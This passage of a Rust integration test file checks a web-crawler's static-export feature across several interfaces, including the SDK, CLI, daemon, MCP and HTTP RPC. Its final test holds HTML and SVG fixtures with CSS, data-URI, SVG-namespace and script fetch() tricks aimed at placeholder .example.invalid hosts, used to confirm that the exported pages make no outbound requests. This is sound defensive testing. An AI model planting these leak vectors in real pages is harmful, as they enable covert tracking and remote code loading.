        assert_eq!(saved_view.manifest_sha256, direct.manifest_sha256());
        verify_folder_manifest(&sdk_linked_view, &saved_view.manifest_sha256);
        view.close();

        let sha = direct.manifest_sha256().to_owned();
        foxhound.close().await.unwrap();
        sha
    });

    // 2. Blocking Rust SDK (Linked/Attached) via `CrawlRunView::export_static`.
    let sdk_blocking_linked = env.folder().join("sdk-blocking-linked");
    {
        let foxhound = goodfetch_foxhound::blocking::Foxhound::connect(
            ConnectOptions::default()
                .engine(EngineChoice::Linked)
                .environment(env.env_os()),
        )
        .unwrap();
        let run_id = RunId::parse(run_id_str).unwrap();
        let view = foxhound.open_crawl_run(&run_id).unwrap();
        let exported = view.export_static().send().unwrap();
        let saved = exported.save_as(&sdk_blocking_linked).send().unwrap();
        assert_eq!(saved.manifest_sha256, manifest_sha);
        verify_folder_manifest(&sdk_blocking_linked, &saved.manifest_sha256);
        view.close();
        foxhound.close().unwrap();
    }

    // 3. CLI `--attached` happy path + exit 13 bad path + exit 14 `0o300` post-switch.
    let cli_attached_out = env.folder().join("cli-attached-out");
    let attached_json = cli_json(
        &env,
        &[
            "run",
            "export-static",
            run_id_str,
            "--attached",
            "--out",
            cli_attached_out.to_str().unwrap(),
            "--json",
        ],
    );
    assert_eq!(attached_json["written"], json!(true));
    assert_eq!(attached_json["manifest_sha256"], json!(manifest_sha));
    verify_folder_manifest(&cli_attached_out, &manifest_sha);

    let bad_file = env.folder().join("cli-bad-file");
    std::fs::write(&bad_file, b"existing").unwrap();
    let bad_out = cli(&env, FOXHOUND)
        .args([
            "run",
            "export-static",
            run_id_str,
            "--attached",
            "--out",
            bad_file.to_str().unwrap(),
            "--json",
        ])
        .run()
        .unwrap();
    assert_eq!(
        bad_out.exit,
        Some(13),
        "expected exit 13: stdout={} stderr={}",
        bad_out.stdout,
        bad_out.stderr
    );
    let bad_json: Value = serde_json::from_str(&bad_out.stdout).unwrap();
    assert_eq!(bad_json["error"]["code"], json!("path_not_writable"));
    assert_eq!(std::fs::read(&bad_file).unwrap(), b"existing");

    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};

        if std::fs::metadata(env.folder()).unwrap().uid() != 0 {
            let parent = env.folder().join("cli-write-only");
            std::fs::create_dir_all(&parent).unwrap();
            let _restore = RestoreMode(parent.clone());
            let dest = parent.join("site");
            std::fs::create_dir_all(&dest).unwrap();
            std::fs::write(dest.join("index.html"), b"cli-prior").unwrap();
            std::fs::set_permissions(&parent, std::fs::Permissions::from_mode(0o300)).unwrap();

            let eacces_out = cli(&env, FOXHOUND)
                .args([
                    "run",
                    "export-static",
                    run_id_str,
                    "--attached",
                    "--out",
                    dest.to_str().unwrap(),
                    "--json",
                ])
                .run()
                .unwrap();
            std::fs::set_permissions(&parent, std::fs::Permissions::from_mode(0o700)).unwrap();

            assert_eq!(
                eacces_out.exit,
                Some(14),
                "expected exit 14 on 0o300 parent: stdout={} stderr={}",
                eacces_out.stdout,
                eacces_out.stderr
            );
            let eacces_json: Value = serde_json::from_str(&eacces_out.stdout).unwrap();
            assert_post_switch_eacces_error(&eacces_json["error"]);
            assert!(
                std::fs::read_to_string(dest.join("index.html"))
                    .unwrap()
                    .contains("Simple Static Site")
            );
        }
    }

    // 4. Daemon mode: CLI `--daemon`, async SDK Daemon (`$/chunk` streaming),
    //    and blocking SDK Daemon (`$/chunk` streaming).
    let daemon =
        Daemon::start_program(&env, Path::new(FOXHOUND), DAEMON_DEADLINE).expect("daemon starts");

    let cli_daemon_out = env.folder().join("cli-daemon-out");
    let daemon_json = cli_json(
        &env,
        &[
            "run",
            "export-static",
            run_id_str,
            "--daemon",
            "--out",
            cli_daemon_out.to_str().unwrap(),
            "--json",
        ],
    );
    assert_eq!(daemon_json["written"], json!(true));
    assert_eq!(daemon_json["manifest_sha256"], json!(manifest_sha));
    verify_folder_manifest(&cli_daemon_out, &manifest_sha);

    let sdk_async_daemon = env.folder().join("sdk-async-daemon");
    runtime.block_on(async {
        let foxhound = Foxhound::connect(
            ConnectOptions::default()
                .engine(EngineChoice::Daemon)
                .environment(env.env_os()),
        )
        .await
        .unwrap();
        let run_id = RunId::parse(run_id_str).unwrap();
        let view = foxhound.open_crawl_run(&run_id).unwrap();
        let exported = view.export_static().await.unwrap();
        assert!(!exported.written());
        let saved = exported.save_as(&sdk_async_daemon).await.unwrap();
        assert!(!saved.written, "Daemon must stream bundle via $/chunk");
        assert_eq!(saved.manifest_sha256, manifest_sha);
        verify_folder_manifest(&sdk_async_daemon, &saved.manifest_sha256);
        view.close();
        foxhound.close().await.unwrap();
    });

    let sdk_blocking_daemon = env.folder().join("sdk-blocking-daemon");
    {
        let foxhound = goodfetch_foxhound::blocking::Foxhound::connect(
            ConnectOptions::default()
                .engine(EngineChoice::Daemon)
                .environment(env.env_os()),
        )
        .unwrap();
        let run_id = RunId::parse(run_id_str).unwrap();
        let view = foxhound.open_crawl_run(&run_id).unwrap();
        let exported = view.export_static().send().unwrap();
        assert!(!exported.written());
        let saved = exported.save_as(&sdk_blocking_daemon).send().unwrap();
        assert!(!saved.written, "Daemon must stream bundle via $/chunk");
        assert_eq!(saved.manifest_sha256, manifest_sha);
        verify_folder_manifest(&sdk_blocking_daemon, &saved.manifest_sha256);
        view.close();
        foxhound.close().unwrap();
    }

    drop(daemon);
}

/// Surface parity across MCP (`goodfetch-foxhound mcp --attached` on both
/// default `crawl` and `--profile data`) and Daemon HTTP JSON-RPC (`POST /v1/rpc`
/// with `http_listener.enabled = true, port = 0`) (#4867).
#[test]
fn static_export_mcp_and_http_daemon_parity() {
    let env = TestEnv::new();
    env.user_configuration(
        "daemon.idle_timeout = 60000\n\
         http_listener.enabled = true\n\
         http_listener.port = 0\n",
    );

    let fixture = build_simple_fixture();
    let seeds = vec![
        fixture.url("/"),
        fixture.url("/page-two"),
        fixture.url("/assets/pixel.png"),
    ];

    let mut engine = attached(&env);
    crawl_warc_run(&mut engine, "static-mcp-http", &seeds);
    assert!(engine.finished());
    drop(fixture);

    // 1. MCP default `crawl` profile + `--profile data`.
    let mcp_crawl_out = env.folder().join("mcp-crawl-out");
    run_mcp_export_static(&env, None, "static-mcp-http", &mcp_crawl_out);

    let mcp_data_out = env.folder().join("mcp-data-out");
    run_mcp_export_static(&env, Some("data"), "static-mcp-http", &mcp_data_out);

    // 2. Daemon HTTP JSON-RPC (`POST /v1/rpc`).
    let _stops = StopsHome(env.home().to_path_buf());
    cli_json(&env, &["daemon", "start", "--json"]);
    let http_addr = daemon_http_listener_address(&env);
    let http_token = cli_json(&env, &["daemon", "http-listener-token", "--json"])["token"]
        .as_str()
        .unwrap()
        .to_owned();

    let (status, rpc_reply) = post_http_rpc(
        http_addr,
        &http_token,
        &json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "run.export_static",
            "params": { "run_id": "static-mcp-http" }
        }),
    );
    assert_eq!(status, 200, "HTTP RPC failed: {rpc_reply}");
    assert!(rpc_reply.get("result").is_some(), "{rpc_reply}");
    assert_eq!(rpc_reply["result"]["entry_point"], json!("index.html"));
    assert_eq!(rpc_reply["result"]["written"], json!(false));
    assert!(
        rpc_reply["result"]["export_id"]
            .as_str()
            .is_some_and(|id| !id.is_empty()),
        "{rpc_reply}"
    );
    let expected_manifest_sha =
        sha256_hex(&std::fs::read(mcp_crawl_out.join("manifest.json")).unwrap());
    assert_eq!(
        rpc_reply["result"]["manifest_sha256"],
        json!(expected_manifest_sha),
        "HTTP Daemon manifest_sha256 must match MCP export"
    );
}

fn assert_zero_egress_in_chromium(
    env: &TestEnv,
    cache: &Path,
    file_path: &Path,
    net_log_name: &str,
) -> String {
    let proxy = CountingProxy::start();
    let net_log_path = env.folder().join(net_log_name);
    let file_url = url::Url::from_file_path(file_path).unwrap().to_string();
    let mut owned_switches = goodfetch_engine::pinned_download::chromium_background_traffic_off();
    owned_switches.push(format!("--proxy-server={}", proxy.proxy_url()));
    owned_switches.push(format!("--log-net-log={}", net_log_path.display()));
    owned_switches.push("--virtual-time-budget=3000".to_owned());
    let switch_refs: Vec<&str> = owned_switches.iter().map(String::as_str).collect();

    let browser = chrome_for_testing_dumping_dom(
        env,
        cache,
        ("static.test", IpAddr::V4(Ipv4Addr::LOCALHOST)),
        &switch_refs,
        &file_url,
    )
    .expect("Chrome for Testing launches for static export");

    let mut dom = String::new();
    let mut browser_stdout = browser.child().stdout.take().unwrap();
    browser_stdout.read_to_string(&mut dom).unwrap();
    let status = browser.close_stdin_and_wait().unwrap();
    assert!(status.success(), "Chrome for Testing exited with {status}");

    let unexpected: Vec<String> = proxy
        .requests()
        .into_iter()
        .filter(|line| {
            let target = line.split_whitespace().nth(1).unwrap_or("");
            !(target.starts_with("components.invalid:")
                || target.starts_with("https://components.invalid/")
                || target.starts_with("http://components.invalid/")
                || target.starts_with("gaia.invalid:")
                || target.starts_with("https://gaia.invalid/")
                || target.starts_with("http://gaia.invalid/"))
        })
        .collect();
    assert!(
        unexpected.is_empty(),
        "opening {} triggered unexpected proxy requests: {unexpected:#?}",
        file_path.display()
    );
    let net_log = NetLog::read(&net_log_path).expect("NetLog parses cleanly");
    let ipv6_route_probe: SocketAddr = "[2001:4860:4860::8888]:443".parse().unwrap();
    let non_loopback: Vec<_> = net_log
        .sockets()
        .iter()
        .filter(|sock| !sock.address.ip().is_loopback() && sock.address != ipv6_route_probe)
        .collect();
    assert!(
        non_loopback.is_empty(),
        "opening {} opened non-loopback sockets: {non_loopback:#?}",
        file_path.display()
    );
    dom
}

/// Real Chromium browser-observer regression for R3 static-export bypasses:
/// CSS `image-set(var(...))`, `-webkit-image-set(var(...))`, `image(var(...))`,
/// `cross-fade(var(...))`, `image-set(attr(...))`, quirks-mode `data:`
/// stylesheet / `@import "data:..."`, non-empty `data:,...` / `data:;base64,`
/// / `data:audio/x-mpegurl,`, inline `<svg><style>` comment/CDATA-split `url()`,
/// and standalone namespace-prefixed `.svg` -> 0 outbound requests in Chromium
/// (#4867).
#[test]
fn static_export_r3_css_functions_svg_namespaces_and_data_uris_zero_egress_in_chromium() {
    let env = TestEnv::new();
    let cache = browser_cache(&env).expect("Playwright Chrome for Testing installed");

    let fixture = StaticFixture::start(|_port| {
        let html = "\
<html><head>
  <link rel=\"stylesheet\" href=\"data:image/png,@import url(https://leak-quirks.example.invalid/q.css)\">
  <style>
    :root { --x: \"https://leak-var.example.invalid/v.png\"; }
    @import \"data:image/png,@import url(https://leak-data-imp.example.invalid/i.css)\";
    .a { background-image: image-set(var(--x) 1x); }
    .b { background-image: -webkit-image-set(var(--x) 1x); }
    .c { background-image: image(var(--x)); }
    .d { background-image: cross-fade(var(--x) 50%, red); }
    .e { background-image: image-set(attr(data-u) 1x); }
  </style>
</head><body class=\"a b c d e\" data-u=\"https://leak-attr.example.invalid/a.png\">
  <h1>R3 Static Export Hardening</h1>
  <img id=\"safe-png\" src=\"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+X2dIAAAAASUVORK5CYII=\">
  <img src=\"data:,@import url(https://leak-empty-data.example.invalid/e.css)\">
  <img src=\"data:;base64,SGVsbG8=\">
  <audio src=\"data:audio/x-mpegurl,https://leak-m3u.example.invalid/list.m3u8\"></audio>
  <iframe src=\"data:image/png;base64,iVBORw0KGgo=\"></iframe>
  <svg><style>body { background: u<!--x-->rl(https://leak-split-comment.example.invalid/c.png); }</style>
  <style>p { background: u<![CDATA[rl(https://leak-split-cdata.example.invalid/d.png)]]>; }</style></svg>
</body></html>";
        let svg = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
<!DOCTYPE svg SYSTEM \"https://leak-dtd.example.invalid/s.dtd\">\n\
<svg:svg xmlns:svg=\"http://www.w3.org/2000/svg\" xmlns:x=\"http://www.w3.org/1999/xlink\" xmlns:xhtml=\"http://www.w3.org/1999/xhtml\" viewBox=\"0 0 10 10\">\n\
  <svg:script>fetch('https://leak-ns-script.example.invalid/s.js')</svg:script>\n\
  <svg:style>rect { fill: url(https://leak-ns-style.example.invalid/p.svg#g); }</svg:style>\n\
  <svg:style><![CDATA[rect { background: url(https://leak-ns-cdata.example.invalid/c.png); }]]></svg:style>\n\
  <svg:image x:href=\"https://leak-ns-img.example.invalid/i.png\" width=\"10\" height=\"10\"/>\n\
  <svg:set attributeName=\"href\" to=\"https://leak-ns-set.example.invalid/s.png\"/>\n\
  <xhtml:iframe src=\"https://leak-ns-frame.example.invalid/f.html\"/>\n\
  <svg:rect width=\"10\" height=\"10\"/>\n\
</svg:svg>\n";
        BTreeMap::from([
            ("/".to_owned(), Route::html(html)),
            ("/ns.svg".to_owned(), Route::svg(svg)),
        ])
    });

    let svg_url = fixture.url("/ns.svg");
    let seeds = vec![fixture.url("/"), svg_url.clone()];
    let mut engine = attached(&env);
    crawl_warc_run(&mut engine, "static-r3-hardening", &seeds);
    drop(fixture);

    let out_dir = env.folder().join("exported-r3");
    let reply = engine.call(
        "export-r3",
        "run.export_static",
        &json!({ "run_id": "static-r3-hardening", "path": out_dir.display().to_string() }),
        &mut |_| None,
    );
    assert!(reply.get("result").is_some(), "export failed: {reply}");
    assert!(engine.finished());

    let files = reply["result"]["files"].as_array().unwrap();
    let svg_local = files
        .iter()
        .find(|f| f["url"].as_str() == Some(svg_url.as_str()))
        .unwrap()["local_path"]
        .as_str()
        .unwrap()
        .to_owned();

    let html_dom =
        assert_zero_egress_in_chromium(&env, &cache, &out_dir.join("index.html"), "r3-html.json");
    assert!(
        html_dom.contains("R3 Static Export Hardening"),
        "{html_dom}"
    );
    assert!(
        html_dom.contains("id=\"safe-png\" src=\"data:image/png;base64,"),
        "{html_dom}"
    );

    let svg_dom =
        assert_zero_egress_in_chromium(&env, &cache, &out_dir.join(&svg_local), "r3-svg.json");
    assert!(!svg_dom.contains("svg:script"), "{svg_dom}");
}
